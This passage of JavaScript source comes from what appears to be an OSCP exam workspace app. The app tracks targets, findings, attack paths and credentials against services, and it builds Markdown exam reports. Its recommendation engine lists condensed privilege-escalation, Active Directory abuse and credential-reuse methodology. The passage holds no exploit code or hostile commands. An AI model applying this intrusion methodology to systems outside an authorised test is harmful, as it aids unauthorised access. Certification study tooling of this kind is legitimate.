function setActiveTarget(id){if(targets.some(t=>t.id===id)){activeTargetId=id;safeStoreSet(STORE+'activeTarget',id);renderOpsSelectors();renderWorkspace();renderReport();renderCredentialMatrix();try{window.dispatchEvent(new CustomEvent('oscp:target-change',{detail:{id}}))}catch(_){}}}
function targetLabel(t){return t?(t.ip||t.host||'bina naam ka target'):'Koi target nahi'}
function confLabel(v){return({unconfirmed:'UNCONFIRMED',prereq:'PREREQ MET',high:'HIGH SIGNAL',exploited:'EXPLOITED',dead:'DEAD END'})[v]||v}
function confClass(v){return'conf-'+v}
function hasSignal(t,k){return(t.signals||[]).includes(k)}

function renderOpsSelectors(){const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))} · ${esc(t.role)}</option>`).join('');['workspaceTarget','credTarget','reportTarget'].forEach(id=>{const s=$('#'+id);if(!s)return;const old=s.value||activeTargetId;s.innerHTML=opts||'<option value="">Koi target nahi</option>';s.value=targets.some(t=>t.id===old)?old:(activeTargetId||targets[0]?.id||'')});const src=$('#credSource');if(src)src.innerHTML='<option value="">source pata nahi</option>'+targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');const tabs=$('#workspaceTabs');if(tabs){tabs.innerHTML=targets.map(t=>`<button class="opsTab ${t.id===activeTargetId?'active':''}" data-wstab="${esc(t.id)}">${esc(targetLabel(t))}</button>`).join('');tabs.querySelectorAll('[data-wstab]').forEach(b=>b.onclick=()=>setActiveTarget(b.dataset.wstab))}}
['workspaceTarget','credTarget','reportTarget'].forEach(id=>{const s=$('#'+id);if(s)s.onchange=()=>setActiveTarget(s.value)});

function recommendActions(t){
 if(!t)return[];const a=[],add=(p,title,why,tag)=>{if(!a.some(x=>x.title===title))a.push({p,title,why,tag})};
 if(!t.status.tcp)add(1,'Full TCP enumeration poori karo','Adhoore service map par exploit ki hypothesis mat banao.','[SERVICE:UNKNOWN]');
 if(!t.status.udp)add(3,'Useful UDP services check karo','Useful UDP se SNMP/DNS aur dusri high-signal services mil sakti hain.','[PORT:161]');
 if((t.role==='web'||hasSignal(t,'web'))&&!t.status.web)add(1,'Web + vhost enumeration poori karo','Pehle sahi hostname/vhost, source, content, backups, auth aur parameters dekho.','[WEB:ENUM]');
 if(hasSignal(t,'creds')&&!t.status.creds)add(1,'Pehle classify karo, phir mile hue credentials validate karo','Pehle local vs domain vs application mark karo; sirf relevant services par sahi auth semantics se validate karo.','[CREDS:FANOUT]');
 if(hasSignal(t,'internal'))add(1,'Pivot route validate karo aur internal host enumerate karo','Pehle routing prove karo, phir naye host ko fresh target samjho.','[PIVOT:FLOW]');
 if(t.role==='dc'||t.role==='ad-member'||hasSignal(t,'domain-creds')){add(1,'AD flow chalao / phir se chalao','DC/DNS/time confirm karo → SMB/LDAP/Kerberos → graph → ACL/delegation/AD CS.','[AD:FLOW]');if(hasSignal(t,'bloodhound'))add(1,'Exact BloodHound edge validate karo','Jab tak precise permission/action confirm na ho, graph edges sirf hypothesis hain.','[AD:ACL]');if(hasSignal(t,'adcs'))add(2,'AD CS prerequisites validate karo','Abuse se pehle vulnerable template/CA/effective rights confirm karo.','[AD:ADCS]')}
 if(t.status.foothold||hasSignal(t,'linux-shell')||hasSignal(t,'windows-shell')){
  if(t.role==='linux'||hasSignal(t,'linux-shell')){if(hasSignal(t,'sudo'))add(1,'sudo path validate karo','Exact command, args, env, controllable files aur GTFOBins/manual behavior confirm karo.','[LINUX:SUDO]');if(hasSignal(t,'suid'))add(1,'Privileged binary ko trace karo','file → strings → ldd/readelf → strace/ltrace → writable dependency.','[LINUX:SUID]');if(hasSignal(t,'systemd'))add(1,'Scheduled privileged execution validate karo','Writable dependency aur exact trigger/timing confirm karo.','[LINUX:SYSTEMD]');if(hasSignal(t,'container'))add(2,'Host-resource control validate karo','Sirf Docker/LXC/NFS hona privilege escalation nahi hai.','[LINUX:CONTAINER]');if(!hasSignal(t,'sudo')&&!hasSignal(t,'suid')&&!hasSignal(t,'systemd'))add(2,'Linux 60-second privesc tree chalao','sudo → SUID → caps → writable → cron/systemd → services → creds → kernel SABSE AAKHIR me.','[LINUX:TREE]')}
  if(t.role==='windows'||hasSignal(t,'windows-shell')){if(hasSignal(t,'seimp'))add(1,'SeImpersonate compatibility validate karo','Exact build + service context + zaroori RPC/service primitive chahiye.','[WIN:SEIMPERSONATE]');if(hasSignal(t,'service'))add(1,'Privileged service control validate karo','SYSTEM/high privilege + writable object + trigger/restart chahiye.','[WIN:SERVICE]');if(hasSignal(t,'task'))add(1,'Scheduled-task dependency validate karo','High-privileged task + writable target + trigger chahiye.','[WIN:TASK]');if(hasSignal(t,'dpapi'))add(2,'Credential-store context inspect karo','Dekho ki DPAPI/masterkey context se secret recover ho sakta hai ya nahi.','[WIN:DPAPI]');if(!hasSignal(t,'seimp')&&!hasSignal(t,'service')&&!hasSignal(t,'task'))add(2,'Windows post-shell workflow chalao','baseline → saved tool output → credentials → privileges → services/tasks → local listeners/apps → driver/kernel SABSE AAKHIR me.','[WIN:WORKFLOW]')}
 }
 if(t.status.foothold&&!t.status.local)add(1,'Local evidence abhi bank karo','local.txt original location se padho, IP+proof capture karo, submit karo, commands record karo.','[EVIDENCE:PACKET]');
 if(t.status.privesc&&!t.status.proof)add(1,'Proof evidence abhi bank karo','proof.txt original location se padho, IP+proof capture karo, submit karo, root/SYSTEM path record karo.','[EVIDENCE:PACKET]');
 if(a.length<3)add(3,'3-minute stuck reset karo','Facts vs assumptions list karo aur sirf agli teen evidence dene wali actions likho.','[STUCK:RESET]');
 return a.sort((x,y)=>x.p-y.p).slice(0,6)
}

function renderWorkspace(){
 const t=activeTarget(),empty=$('#workspaceEmpty'),body=$('#workspaceBody');if(!empty||!body)return;if(!t){empty.style.display='block';body.style.display='none';return}empty.style.display='none';body.style.display='block';
 $('#workspaceTarget').value=t.id;$('#wsRole').value=t.role;$('#wsStage').value=t.stage;$('#wsIP').value=t.ip||'';$('#wsHost').value=t.host||'';$('#wsConfidence').value=t.confidence;const pp=$('#wsPointsPossible'),pa=$('#wsPointsAwarded');if(pp)pp.value=t.pointsPossible||'';if(pa)pa.value=t.pointsAwarded||'';['wsIP','wsHost'].forEach(id=>{const el=$('#'+id);if(el)el.defaultValue=el.value});
 $('#signalGrid').innerHTML=V7_SIGNALS.map(([k,l,tag])=>`<button class="signal ${hasSignal(t,k)?'on':''}" data-sig="${k}" title="${esc(tag)}" aria-pressed="${hasSignal(t,k)}" aria-label="${esc(l)} signal ${hasSignal(t,k)?'on':'off'}">${esc(l)}</button>`).join('');
 $$('#signalGrid [data-sig]').forEach(b=>b.onclick=()=>{const k=b.dataset.sig;t.signals=hasSignal(t,k)?t.signals.filter(x=>x!==k):[...t.signals,k];t.updated=Date.now();saveTargets();renderWorkspace()});
 $('#nextActionEngine').innerHTML='<div class="tiny">Status ke hisaab se, time: '+new Date().toLocaleTimeString()+'</div>'+recommendActions(t).map(r=>`<div class="rec p${r.p}"><div class="row" style="justify-content:space-between"><div><div class="recTitle">${esc(r.title)}</div><div class="recWhy">${esc(r.why)}</div></div><button class="btn" data-rectag="${esc(r.tag)}">${esc(r.tag)}</button></div></div>`).join('');
 $$('[data-rectag]').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.rectag;switchView('searchView');renderSearch(b.dataset.rectag)});
 $('#findingsList').innerHTML=t.findings.length?t.findings.map((f,i)=>`<div class="finding"><div><b>${esc(f.title)}</b><div class="tiny">${esc(f.tag||'')}</div></div><select class="findingConf" data-fi="${i}" aria-label="Confidence: ${esc(f.title)}"><option value="unconfirmed">UNCONFIRMED (confirm nahi)</option><option value="prereq">PREREQ MET (shart poori)</option><option value="high">HIGH SIGNAL</option><option value="exploited">EXPLOITED (ho gaya)</option><option value="dead">DEAD END (raasta band)</option></select><button class="btn bad delFinding" data-fi="${i}">×</button></div>`).join(''):'<div class="muted">Abhi koi finding record nahi hui.</div>';
 $$('.findingConf').forEach(s=>{s.value=t.findings[+s.dataset.fi].confidence||'unconfirmed';s.onchange=()=>{t.findings[+s.dataset.fi].confidence=s.value;saveTargets();renderWorkspace();}});
 $$('.delFinding').forEach(b=>b.onclick=()=>{t.findings.splice(+b.dataset.fi,1);saveTargets();renderWorkspace()});
 $$('.wsNext').forEach(x=>x.value=t.next[+x.dataset.i]||'');$('#wsNotes').value=t.notes||'';$$('.wsNext').forEach(x=>x.defaultValue=x.value);$('#wsNotes').defaultValue=$('#wsNotes').value;
 $('#pathList').innerHTML=t.path.length?t.path.map((p,i)=>`<div class="pathStep"><span class="chip">${esc(p.type)}</span><span>${esc(p.label)}</span><select class="pathResult" data-pi="${i}" aria-label="Result: ${esc(p.label)}"><option>observed</option><option>validated</option><option>success</option><option>dead-end</option></select><button class="btn bad delPath" data-pi="${i}">×</button></div>`).join(''):'<div class="muted">Abhi koi attack-path step nahi hai.</div>';
 $$('.pathResult').forEach(s=>{s.value=t.path[+s.dataset.pi].result||'observed';s.onchange=()=>{t.path[+s.dataset.pi].result=s.value;saveTargets();}});
 $$('.delPath').forEach(b=>b.onclick=()=>{t.path.splice(+b.dataset.pi,1);saveTargets();renderWorkspace();});
 renderGate($('#workspaceGate'),t);const missing=evidenceMissing(t);$('#gateSummary').textContent=missing.length?`${missing.length} claimed-objective evidence item(s) abhi bhi missing hain.`:'Claimed-objective evidence gate poora ho gaya.';
 const done=t.findings.filter(f=>f.confidence==='exploited').length,high=t.findings.filter(f=>f.confidence==='high').length;$('#wsMetrics').innerHTML=`<div><div class="opsMetric">${t.findings.length}</div><div class="opsMetricLabel">findings</div></div><div><div class="opsMetric">${high}</div><div class="opsMetricLabel">high signal</div></div><div><div class="opsMetric">${done}</div><div class="opsMetricLabel">exploited</div></div><div><div class="opsMetric">${t.path.length}</div><div class="opsMetricLabel">path steps</div></div>`
}
['wsPointsPossible','wsPointsAwarded'].forEach(id=>{const el=$('#'+id);if(el)el.onchange=()=>{const t=activeTarget();if(!t)return;const v=Math.max(0,Math.round(+el.value||0));if(id==='wsPointsPossible')t.pointsPossible=v;else t.pointsAwarded=v;saveTargets();renderWorkspace()}});
['wsRole','wsStage','wsIP','wsHost','wsConfidence'].forEach(id=>{$('#'+id).onchange=()=>{const t=activeTarget();if(!t)return;const requestedStage=$('#wsStage').value;if(id==='wsStage'&&requestedStage==='complete'){const miss=evidenceMissing(t);if(miss.length){alert('Evidence gate poora nahi hua. Missing:\n- '+miss.join('\n- '));$('#wsStage').value=t.stage;return}}t.role=$('#wsRole').value;t.stage=requestedStage;t.ip=$('#wsIP').value;t.host=$('#wsHost').value;t.confidence=$('#wsConfidence').value;t.updated=Date.now();saveTargets();renderWorkspace();}});
$$('.wsNext').forEach(x=>x.onchange=()=>{const t=activeTarget();if(t){t.next[+x.dataset.i]=x.value;saveTargets();x.defaultValue=x.value}});
$('#wsNotes').onchange=()=>{const t=activeTarget();if(t){t.notes=$('#wsNotes').value;saveTargets();$('#wsNotes').defaultValue=$('#wsNotes').value}};
$('#addFinding').onclick=()=>{const t=activeTarget(),title=$('#findingTitle').value.trim();if(!t||!title)return;t.findings.push({title,tag:$('#findingTag').value.trim(),confidence:$('#findingConfidence').value,created:Date.now()});$('#findingTitle').value='';$('#findingTag').value='';saveTargets();renderWorkspace();};
$('#addPath').onclick=()=>{const t=activeTarget(),label=$('#pathLabel').value.trim();if(!t||!label)return;t.path.push({label,type:$('#pathType').value,result:'observed',created:Date.now()});$('#pathLabel').value='';saveTargets();renderWorkspace();};
$('#workspaceAddTarget').onclick=()=>{const t=newTarget();targets.push(t);activeTargetId=t.id;saveTargets();renderOpsSelectors();renderWorkspace()};
$('#workspaceDeleteTarget').onclick=()=>{const el=document.body,t=activeTarget();if(!t)return;const id=t.id,label=targetLabel(t);if(!confirm('Delete target '+label+'?'))return;snapshotNow('before target delete: '+label);targets=targets.filter(x=>x.id!==id);if(activeTargetId===id)activeTargetId=targets[0]?.id||'';saveTargets();renderOpsSelectors();renderAllV7();renderWorkspace();toast('Target deleted — Recovery snapshot retained')};
$('#openReportForTarget').onclick=()=>{switchView('reportsView');renderReport()};


function renderCredentialMatrix(){
 const head=$('#credHead'),body=$('#credBody'),t=activeTarget();if(!head||!body)return;$('#credTarget').value=t?.id||'';head.innerHTML='<th>Credential</th><th>Type</th><th>Scope</th><th>Secret</th><th>Source</th>'+V7_SERVICES.map(s=>`<th>${s}</th>`).join('')+'<th></th>';
 if(!credentials.length){body.innerHTML='<tr><td colspan="14" class="muted">Abhi koi credential nahi hai.</td></tr>';return}
 body.innerHTML=credentials.map(c=>{const secret=sessionCredentialSecrets[c.id]||c.secret||'';return`<tr data-cid="${esc(c.id)}"><td><b>${esc(c.user)}</b></td><td>${esc(c.type)}</td><td>${esc(c.scope)}</td><td>${secret?`<span title="Is credential ka secret hai (value jaan-boojh kar nahi dikhayi gayi)">${'•'.repeat(Math.min(12,Math.max(6,secret.length)))}</span>`:'—'}</td><td>${esc(targetLabel(targets.find(x=>x.id===c.sourceTarget)))}</td>${V7_SERVICES.map(s=>{const k=(t?.id||'none')+'|'+s,raw=c.checks?.[k],st=V7_MATRIX_STATES.includes(raw)?raw:'untested';return`<td><button class="mstat m-${st}" data-cid="${esc(c.id)}" data-svc="${s}" title="Status badalne ke liye click karo: ${st}">${st}</button></td>`}).join('')}<td><button class="btn bad credDel" data-cid="${esc(c.id)}">×</button></td></tr>`}).join('');
 $$('.mstat').forEach(b=>b.onclick=()=>{if(!t)return;const c=credentials.find(x=>x.id===b.dataset.cid),k=t.id+'|'+b.dataset.svc,cur=c.checks[k]||'untested';c.checks[k]=V7_MATRIX_STATES[(V7_MATRIX_STATES.indexOf(cur)+1)%V7_MATRIX_STATES.length];if(['valid','admin'].includes(c.checks[k])){t.signals=[...new Set([...(t.signals||[]),'creds'])];t.status.creds=true}saveOps();saveTargets();renderCredentialMatrix();renderWorkspace()});
 $$('.credDel').forEach(b=>b.onclick=()=>{if(confirm('Ye credential record delete karun?')){credentials=credentials.filter(x=>x.id!==b.dataset.cid);delete sessionCredentialSecrets[b.dataset.cid];saveOps();renderCredentialMatrix()}});
 $('#credMatrixHint').textContent=t?`Matrix destination: ${targetLabel(t)}. Status har credential × target × service ke hisaab se store hota hai.`:'Pehle target select/add karo.'
}
$('#showAddCred').onclick=()=>{$('#addCredCard').style.display=$('#addCredCard').style.display==='none'?'block':'none'};
$('#addCredential').onclick=()=>{const user=$('#credUser').value.trim();if(!user)return;const id=crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),secret=$('#credSecret').value;credentials.push({id,user,type:$('#credType').value,scope:$('#credScope').value,sourceTarget:$('#credSource').value,secret:persistSecrets?secret:'',checks:{},notes:'',created:Date.now()});sessionCredentialSecrets[id]=secret;$('#credUser').value='';$('#credSecret').value='';saveOps();renderCredentialMatrix();toast('Credential add ho gaya')};


function evidenceClaims(t){return window.OSCP_UTILS.evidenceClaims(t)}
function requiredEvidence(t){return window.OSCP_UTILS.requiredEvidence(t)}
function evidenceMissing(t){return window.OSCP_UTILS.evidenceMissing(t)}
function renderGate(root,t){if(!root||!t)return;const required=new Set(requiredEvidence(t).map(([k])=>k));root.innerHTML=V7_EVIDENCE.map(([k,l])=>`<label class="gateItem ${t.evidence?.[k]?'ok':'miss'}"><input type="checkbox" data-ev="${k}" ${t.evidence?.[k]?'checked':''}> ${esc(l)}${required.has(k)?' <span class="tiny">(claimed access ke liye zaroori)</span>':''}</label>`).join('');root.querySelectorAll('[data-ev]').forEach(x=>x.onchange=()=>{t.evidence[x.dataset.ev]=x.checked;saveTargets();renderWorkspace();renderReport();renderSubmission()})}
function syncReportFields(t){if(!t)return;[['rTitle','title'],['rFoothold','foothold'],['rPrivesc','privesc'],['rCommands','commands'],['rScreens','screens'],['rRemediation','remediation']].forEach(([id,k])=>{const el=$('#'+id);el.value=t.report[k]||'';el.defaultValue=el.value})}
function controlPanelMarkdown(t){const check=window.OSCP_UTILS?.controlPanelCheck?.(t,t.report?.controlPanelObjectives||'');if(!check||!check.hasList)return'No Exam Control Panel objective list pasted — the evidence gate below only checks objectives claimed in this app. Paste the list in Evidence & Report to check claimed objectives against it.';const unclaimed=new Set(check.unclaimed.map(l=>l.raw));const lines=check.lines.map(l=>`- ${l.raw} — ${l.kind==='other'?'listed — not auto-matched, check manually':(unclaimed.has(l.raw)?'NOT YET CLAIMED':'claimed')}`).join('\n');const extra=check.claimedNotListed.length?`\n\n> **Claimed here but NOT in the pasted Control Panel list:** ${check.claimedNotListed.join(', ')} — check the Control Panel before trusting the claim.` :'';return lines+extra}
function reportMarkdown(t){const creds=credentials.filter(c=>c.sourceTarget===t.id).map(c=>`- ${c.user} (${c.type}, ${c.scope}) — source: ${targetLabel(t)}`).join('\n')||'- None recorded from this target';const finds=t.findings.map(f=>`- **${f.title}** — ${confLabel(f.confidence)} ${f.tag||''}`).join('\n')||'- None recorded';const path=t.path.map((p,i)=>`${i+1}. **${p.type}** — ${p.label} (${p.result})`).join('\n')||'1. Not recorded';const miss=evidenceMissing(t);return`# ${t.report.title||targetLabel(t)+' — OSCP Target'}\n\n## Target\n\n- **IP:** ${t.ip||''}\n- **Hostname:** ${t.host||''}\n- **Role:** ${t.role}\n- **Stage:** ${t.stage}\n\n## Enumeration / Key Findings\n\n${finds}\n\n## Foothold\n\n${t.report.foothold||'Not recorded — fill in before submitting'}\n\n## Privilege Escalation\n\n${t.report.privesc||'Not recorded — fill in before submitting'}\n\n## Attack Path\n\n${path}\n\n## Exact Commands / Reproduction\n\n\`\`\`text\n${t.report.commands||'Not recorded — fill in before submitting'}\n\`\`\`\n\n## Credential Material Discovered\n\n${creds}\n\n## Evidence / Screenshots\n\n${t.report.screens||'Not recorded — fill in before submitting'}\n\n## Remediation Notes\n\n${t.report.remediation||'Not recorded — fill in before submitting'}\n\n## Control Panel objectives (pasted)\n\n${controlPanelMarkdown(t)}\n\n## Evidence Gate\n\n${V7_EVIDENCE.map(([k,l])=>`- [${t.evidence?.[k]?'x':' '}] ${l}`).join('\n')}\n\n${miss.length?`> **NOT REPORT-READY:** ${miss.join('; ')}`:'> **Evidence gate satisfied for currently claimed objectives.**'}\n`}
function renderReport(){const t=activeTarget();if(!t)return;$('#reportTarget').value=t.id;syncReportFields(t);const review=$('#rNeedsReview'),reviewStatus=$('#reportReviewStatus');if(review)review.checked=!!t.report.reviewNeeded;if(reviewStatus){reviewStatus.textContent=t.report.reviewNeeded?'⚠ Report review chahiye':'✓ Review flag clear hai';reviewStatus.className='chip '+(t.report.reviewNeeded?'warn':'good')}renderGate($('#reportGate'),t);const miss=evidenceMissing(t);const reviewWarn=t.report.reviewNeeded?'<div class="rec p2"><b>Report review flag ON hai.</b><br><span class="tiny">Final export se pehle commands, screenshots aur narrative phir se padho.</span></div>':'';$('#reportGateSummary').innerHTML=reviewWarn+(miss.length?`<div class="rec p1"><b>Claimed-objective evidence adhoora hai.</b><br>${miss.map(esc).join('<br>')}<br><span class="tiny">Sirf wahi objectives mark karo jo sach me achieve kiye; Exam Control Panel hi authoritative hai.</span></div>`:'<div class="rec p1" style="border-left-color:var(--good)"><b>Abhi claimed objectives ke liye evidence gate poora hai.</b><br><span class="tiny">Har target objective aur point value ke liye Exam Control Panel hi authoritative hai.</span></div>');renderControlPanelCheck(t);$('#reportPreview').value=reportMarkdown(t);$('#reportPreview').defaultValue=$('#reportPreview').value;}
/* R2 #912 (3 Dec 2026): check claimed objectives against the PASTED Exam
   Control Panel list, not against the app's own claims. The textarea is
   only re-synced when it is not focused, so typing is never clobbered by
   a re-render; the status line is the live verdict. */
function renderControlPanelCheck(t){const ta=$('#controlPanelObjectives'),st=$('#controlPanelObjectivesStatus');if(ta&&document.activeElement!==ta){ta.value=t.report?.controlPanelObjectives||'';ta.defaultValue=ta.value}if(!st)return;const check=window.OSCP_UTILS?.controlPanelCheck?.(t,t.report?.controlPanelObjectives||'');st.replaceChildren();const line=(label,text)=>{const d=document.createElement('div');if(label){const b=document.createElement('b');b.textContent=label;d.append(b,document.createTextNode(' '))}if(text)d.append(document.createTextNode(text));return d};if(!check||!check.hasList){const d=document.createElement('div');d.className='tiny';d.textContent='Control Panel list paste nahi ki — gate sirf tumhare khud claimed objectives check karta hai. Is circularity ko todne ke liye upar list paste karo.';st.append(d);return}st.append(line('',check.lines.length+' pasted objective(s)'));if(check.unclaimed.length)st.append(line('Abhi claim nahi kiye:',check.unclaimed.map(l=>l.raw).join('; ')));if(check.claimedNotListed.length)st.append(line('Yahan claim kiye par pasted list me nahi hain:',check.claimedNotListed.join(', ')+' — check the Control Panel before trusting the claim.'));if(check.other.length)st.append(line('Listed hain, auto-match nahi hue (manually check karo):',check.other.map(l=>l.raw).join('; ')));if(!check.unclaimed.length&&!check.claimedNotListed.length){const d=document.createElement('div');const b=document.createElement('b');b.textContent='Saare pasted local/proof objectives claimed hain, aur har claimed objective pasted list me hai.';d.append(b);st.append(d)}}
$('#controlPanelObjectives').oninput=()=>{const t=activeTarget();if(!t)return;t.report.controlPanelObjectives=$('#controlPanelObjectives').value;clearTimeout(reportDebounce);reportDebounce=setTimeout(()=>{saveTargets();renderReport()},250)};
['rTitle','rFoothold','rPrivesc','rCommands','rScreens','rRemediation'].forEach(id=>{$('#'+id).oninput=()=>{const t=activeTarget();if(!t)return;const key={rTitle:'title',rFoothold:'foothold',rPrivesc:'privesc',rCommands:'commands',rScreens:'screens',rRemediation:'remediation'}[id];t.report[key]=$('#'+id).value;clearTimeout(reportDebounce);reportDebounce=setTimeout(()=>{saveTargets();renderReport()},250)}});
$('#rNeedsReview').onchange=()=>{const t=activeTarget();if(!t)return;t.report.reviewNeeded=$('#rNeedsReview').checked;saveTargets();renderReport();};
$('#generateReport').onclick=renderReport;$('#copyReport').onclick=async()=>{const ok=await copyText($('#reportPreview').value);setCopyStatus($('#copyReport'),ok,'Report copy ho gaya','Copy blocked ho gaya');toast(ok?'Report copy ho gaya':'Copy blocked ho gaya')};
function downloadText(name,text,type='text/plain'){const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([text],{type}));a.download=name;a.click();setTimeout(()=>URL.revokeObjectURL(a.href),500)}
const stampFile=()=>new Date().toISOString().slice(0,16).replace(/[-:T]/g,'');
$('#downloadReport').onclick=()=>{const t=activeTarget();if(!t)return;const safe=(t.host||t.ip||'target').replace(/[^a-z0-9_-]+/gi,'_');downloadText(`OSCP-${safe}-report-${stampFile()}.md`,reportMarkdown(t),'text/markdown')};
$('#downloadAllReports').onclick=()=>{if(!targets.length)return;const bundle=targets.map(t=>reportMarkdown(t)).join('\n\n---\n\n');downloadText('OSCP-all-targets-report-'+stampFile()+'.md',bundle,'text/markdown')};

function toggleFavorite(anchor){favorites=favorites.includes(anchor)?favorites.filter(x=>x!==anchor):[...favorites,anchor];saveOps();/* #966: pin buttons + favorites list update even when the search view is not the one re-rendering. */$$('[data-pin]').forEach(b=>{if(b.dataset.pin===anchor)b.textContent=(favorites.includes(anchor)?'★':'☆')+' Pin karo'});if($('#searchView')?.classList.contains('active'))renderSearch($('#globalSearch').value)}
/* R2-510: a favourited anchor removed in a new version used to vanish silently
   while the favourite stayed stored. It now renders as a dead row so the user
   can see it and remove it. */
/* #496/#499/#502/#504: single live renderSearch; owns the reference-ready
   loading state ("Preparing…" — never a false "No match"); empty container
   on zero results; no ranking score; same role/tabindex as show-more rows. */
function renderSearch(q){q=q||'';let clean=String(q).trim();
 if(typeof syncSearchInputs==='function')syncSearchInputs(q);
 if(!clean||!normCore(clean)){$('#searchStats').textContent='Tag, port, error, privilege, tool, ya clue type karo.';const rec=safeStoredArray('oscp:recent-searches:v1').filter(x=>typeof x==='string').slice(0,8);$('#searchResults').replaceChildren();if(rec.length){const wrap=document.createElement('div');wrap.className='recentSearches';const lab=document.createElement('span');lab.className='tiny';lab.textContent='Haal ki searches:';wrap.append(lab);for(const r of rec){const b=document.createElement('button');b.className='chip click';b.type='button';b.dataset.recent=r;b.textContent=r;wrap.append(b)}$('#searchResults').append(wrap)}$$('[data-recent]').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.recent;renderSearch(b.dataset.recent)});return}
 if(!window.OSCP_REFERENCE_READY){ensureSearchItems();$('#searchStats').textContent='Search ke liye embedded reference taiyaar ho raha hai…';const loading=document.createElement('div');loading.className='card muted';loading.textContent='Offline methodology index ek baar load ho raha hai. Ready hote hi tumhari query apne aap chalegi.';$('#searchResults').replaceChildren(loading);return}
 const _lim=window.OSCP_SEARCH_CORE?.SEARCH_RESULT_LIMIT||60;
 const _all=ensureSearchItems().map(x=>({...x,score:fuzzyScore(x,clean)})).filter(x=>x.score>0).sort((a,b)=>b.score-a.score);
 const _total=_all.length; /* #869: count before slicing */
 let scored=_all.slice(0,_lim);
 const _long=clean.split(/\\s+/).filter(Boolean).length>8;
 /* #857: a tag that names exactly one section opens it directly. */
 const bindTags=()=>$$('[data-tag]').forEach(c=>c.onclick=()=>{const tag=c.dataset.tag;const hits=ensureSearchItems().filter(x=>(x.tags||[]).includes(tag));if(hits.length===1){openRef(hits[0].anchor);return}$('#globalSearch').value=tag;renderSearch(tag)});
 if(_total&&clean.length>=2){try{const rec=[clean,...safeStoredArray('oscp:recent-searches:v1').filter(x=>typeof x==='string'&&x!==clean)].slice(0,8);safeStoreSet('oscp:recent-searches:v1',JSON.stringify(rec))}catch(_){}}
 $('#searchStats').textContent=(_total?_total>_lim?`matches dikh rahe hain — ${_lim} / ${_total} matches, query: "${clean}" — query chhoti karo`:`${_total} best matches, query: "${clean}"`:`Koi match nahi, query: "${clean}"`)+(_long?' — sirf pehle 8 terms check hue; poora error Output Analyzer me paste karo':'');
 if(!_total){ /* #868: zero results get help, not an empty list. */
   const firstTok=clean.split(/\s+/)[0].toLowerCase();
   const tags=[...new Set(ensureSearchItems().flatMap(x=>x.tags||[]))].filter(t=>t.toLowerCase().includes(firstTok)).slice(0,6);
   $('#searchResults').innerHTML=`<div class="card"><b>Koi result nahi, query: "${esc(clean)}".</b><div class="muted" style="margin:6px 0">${tags.length?'Sabse paas ke tags: '+tags.map(t=>`<button class="chip click" type="button" data-tag="${esc(t)}">${esc(t)}</button>`).join(' '):'Chhota term, port number, ya [TAG:NAME] tag try karo.'}</div><div class="row"><button class="btn zeroGoto" data-goto="serviceRouterView" type="button">Service Router →</button><button class="btn zeroGoto" data-goto="methodTreesView" type="button">Method Trees →</button></div></div>`;
   $$('.zeroGoto').forEach(b=>b.onclick=()=>switchView(b.dataset.goto));bindTags();return}
 $('#searchResults').innerHTML=scored.map(x=>{const snip=window.OSCP_SEARCH_CORE?.snippetFor?window.OSCP_SEARCH_CORE.snippetFor(x.text,clean):'';const raw=x.text.replace(/\s+/g,' ').trim();const tok=clean.split(/\s+/)[0].toLowerCase(),at=raw.toLowerCase().indexOf(tok);const fb=at<0?(raw.length>200?raw.slice(0,200)+'…':raw):(at>80?'…':'')+raw.slice(Math.max(0,at-80),at+120)+(at+120<raw.length?'…':'');const shown=snip||fb,e2=esc(shown),tk=esc(clean.split(/\s+/)[0]||''),p=tk?e2.toLowerCase().indexOf(tk.toLowerCase()):-1;const html=p>=0?e2.slice(0,p)+'<mark>'+e2.slice(p,p+tk.length)+'</mark>'+e2.slice(p+tk.length):e2;return`<div class="result" role="option" tabindex="-1"><div class="row" style="justify-content:space-between"><div class="resultTitle">${esc(x.title)}</div><div><button class="btn pinRef" data-pin="${esc(x.anchor)}">${favorites.includes(x.anchor)?'★':'☆'} Pin karo</button></div></div>${x.path?`<div class="resultPath">${esc(x.path)}</div>`:''}${x.cmd?`<code class="resultCmd">${esc(x.cmd)}</code>`:''}<div class="chips">${(x.tags||[]).slice(0,8).map(t=>`<button class="chip click" type="button" data-tag="${esc(t)}">${esc(t)}</button>`).join('')}</div><div class="resultText">${html}</div><button class="btn" data-open="${esc(x.anchor)}" ${x.view?`data-view="${esc(x.view)}"`:''}>${x.view?'View kholo →':'Full reference me kholo →'}</button></div>`}).join('');
 $$('[data-open]').forEach(b=>b.onclick=()=>{if(b.dataset.view){switchView(b.dataset.view);const el=document.getElementById(b.dataset.open);if(el&&b.dataset.open!==b.dataset.view)el.scrollIntoView({block:'start'});return}openRef(b.dataset.open)});
 bindTags();$$('[data-pin]').forEach(b=>b.onclick=()=>toggleFavorite(b.dataset.pin))}


/* #514-#523: `oscp:` keys are user state; they ride in the session payload
   under `oscpColon`. The multi-tab claim is coordination state, excluded. */
/* #666: direct localStorage use is intentional — enumerates every `oscp:`
   key, which no guard helper does (same for the loops below). */
function oscpColonState(){const out={};try{for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34')out[k]=localStorage.getItem(k)||''}}catch(e){}return out}
function sessionPayload(includeSecrets=false){const tg=targets.map(t=>({...t,creds:includeSecrets?(sessionSecrets[t.id]||t.creds||''):''}));const cr=credentials.map(c=>({...c,secret:includeSecrets?(sessionCredentialSecrets[c.id]||c.secret||''):''}));const set={...settings,PASSWORD:includeSecrets?settings.PASSWORD:''};return{app:'OSCP-Exam-OS',version:SESSION_SCHEMA_VERSION,exported:new Date().toISOString(),targets:tg,credentials:cr,favorites,settings:set,persistSecrets:false,activeTargetId,preflight:preflightData,
 /* #513: the clock-restore safety net must survive a profile loss. */
 lastExamStart:safeStoredJSON(STORE+'lastExamStart',null),
 /* #527: credential×service test history (lockout protection) is part of
    the session, or a restore silently re-marks everything untested. */
 credTested:safeStoredJSON(STORE+'credTested',{}),
 /* Banked checklist records travel with the session, not just the browser. */
 bankChecklist:safeStoredJSON(STORE+'bankChecklist',{}),
 /* #526: the stuck log is part of the session's exam signal. */
 stuckLog:safeStoredJSON(STORE+'stuckLog',[]),
 oscpColon:oscpColonState()}}
async function sha256Text(text){
